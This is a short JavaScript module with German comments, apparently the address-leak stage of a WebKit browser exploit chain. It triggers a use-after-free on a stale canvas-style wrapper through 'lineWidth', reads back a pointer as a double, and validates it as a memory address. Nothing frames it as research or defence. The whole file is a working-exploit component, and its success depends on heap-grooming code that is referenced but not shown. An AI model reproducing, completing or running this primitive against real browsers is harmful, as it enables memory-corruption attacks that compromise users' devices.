window.KerAddrof = {
    leakAddress: async function(staleWrapper, structArr) {
        KerUtils.log("Addrof", "Triggering realloc via valueOf...", "warn");
        
        // Wir zwingen WebKit, den Pointer als Double zu interpretieren
        let leakedDouble = 0;
        try {
            // Hinweis: Dies erfordert das genaue Heap-Grooming aus v62/v68
            staleWrapper.lineWidth = 11.110011; 
            leakedDouble = staleWrapper.lineWidth;
        } catch(e) {
            KerUtils.log("Addrof", "Failed to read lineWidth: " + e.message, "error");
            return '0x0';
        }

        let hexAddr = KerUtils.doubleToHex(leakedDouble);
        
        // Validierung der Adresse
        if (hexAddr.startsWith("0x0000") || hexAddr.startsWith("0x7f") || hexAddr.startsWith("0x00007f")) {
            KerUtils.log("Addrof", "Leak successful: " + hexAddr, "success");
            return hexAddr;
        } else {
            KerUtils.log("Addrof", "Leak failed. Got garbage: " + hexAddr, "error");
            return '0x0'; // Fallback
        }
    }
};
